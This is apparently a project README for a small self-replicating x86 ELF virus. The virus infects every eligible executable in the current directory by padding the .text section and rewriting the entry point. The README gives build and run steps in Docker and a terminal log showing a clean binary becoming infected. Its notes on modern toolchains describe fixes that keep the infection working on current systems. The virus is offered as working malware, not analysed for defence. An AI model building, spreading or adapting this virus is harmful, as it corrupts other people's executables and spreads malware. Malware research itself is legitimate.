ELF x86 appender virus in 800b
===============================
The virus infects every infectable elf executable in the current directory using [Silvio's](https://en.wikipedia.org/wiki/Silvio_Cesare) classic .text section padding technique. Without debugging symbols it comes in at 800b

* mmap host for improved efficiency 
* virus length using jmp trick so no bootstrapping
* overwrites ELF header entry point
* 32bit only

Compile
-------

The virus runs in docker although you do not have to use docker. To compile the image run 

`docker build -t virus .`. 

To run the image use the `docker.sh` script. Once inside the docker container do `cd /virus/ && make` to compile. The virus code and host will be stored in `/tmp`

```
18:57 $ ./docker.sh

root@5d3f53a66f94:/# cd /virus/
root@5d3f53a66f94:/virus# make
root@5d3f53a66f94:/virus# cd /tmp/

root@5d3f53a66f94:/tmp# ./info.sh host
**** host ****
cb261f205ba23d2fcc49fecbcd91e072  host
entry point address:              0x8048320
host is clean

root@5d3f53a66f94:/tmp# ./info.sh appender
**** appender ****
81cb4c926b9da8cea19806f1fda2c658  appender
entry point address:              0x80482f0
appender is infected

root@203ff78bcad2:/tmp# ./host
hello world
root@203ff78bcad2:/tmp# ./appender
infect
root@203ff78bcad2:/tmp# ./host
infect
hello world

root@5d3f53a66f94:/tmp# ./info.sh host
**** host ****
72f68dd92d78201725a85b4b00254848  host
entry point address:              0x80485bd
host is infected
```

Notes (modern toolchains)
-------------------------

* On ARM hosts (e.g. Apple Silicon) pin the image to amd64:
  `docker build --platform linux/amd64 -t virus .` (what `build.sh` does)
* The Makefile uses `gcc -m32 -no-pie`: modern gcc defaults to PIE and the
  virus only infects `ET_EXEC` executables (`e_type == 2`)
* `appender.s` reads the file size at offset 44 of the i386 stat struct;
  offset 20 is `st_nlink` (1), which makes `mmap2(len=0)` fail and kills
  the scan on the first file
* `find_tphdr` no longer requires `p_offset == 0`: modern linkers split
  segments and page-align the text segment at `0x1000` (the
  `vaddr - p_offset` delta is still `0x08048000`, so the entry point
  trick still works)
* The `infect` banner is written to fd 0 (stdin), so it only shows up on a
  tty — use `./docker.sh` (`-i -t`) to see it

